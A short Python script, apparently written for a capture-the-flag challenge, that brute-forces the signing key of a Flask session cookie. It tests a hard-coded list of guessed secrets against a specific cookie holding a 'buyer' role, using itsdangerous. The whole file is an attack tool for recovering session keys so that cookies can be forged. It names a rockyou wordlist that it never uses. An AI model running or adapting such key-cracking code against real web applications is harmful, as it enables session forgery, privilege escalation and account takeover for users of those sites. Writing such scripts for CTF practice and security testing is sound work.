import sys
from flask.json.tag import TaggedJSONSerializer
from itsdangerous import URLSafeTimedSerializer, BadSignature

cookie_str = "eyJyb2xlIjoiYnV5ZXIiLCJ1c2VyIjoiYl92ZG10d3AifQ.apkwIw.b3yzo3Fe3YV5J39yQ9I_4XBXlgE"

common_keys = [
    "secret", "secret_key", "nosj", "NOSJ", "flagyard", "FLAGYARD",
    "supersecret", "key", "admin", "123456", "password", "app", "flask",
    "change_me", "development", "production", "default", "nosj_secret",
    "nosj_secret_key", "secretkey", "secret-key", "safcsp", "SAFCSP",
    "first_man_standing", "FirstManStanding", "ecommerce", "e-commerce"
]

# Wordlist search
wordlist_file = "/usr/share/wordlists/rockyou.txt"

print(f"[*] Testing {len(common_keys)} common keys...")
found = None
for k in common_keys:
    try:
        s = URLSafeTimedSerializer(
            secret_key=k,
            salt='cookie-session',
            serializer=TaggedJSONSerializer(),
            signer_kwargs={'key_derivation': 'hmac', 'digest_method': 'sha1'}
        )
        data = s.loads(cookie_str)
        print(f"[+] FOUND SECRET KEY: {repr(k)} -> Data: {data}")
        found = k
        break
    except BadSignature:
        pass
    except Exception as e:
        pass

if not found:
    print("[*] Key not in top list. Running flask-unsign if available...")
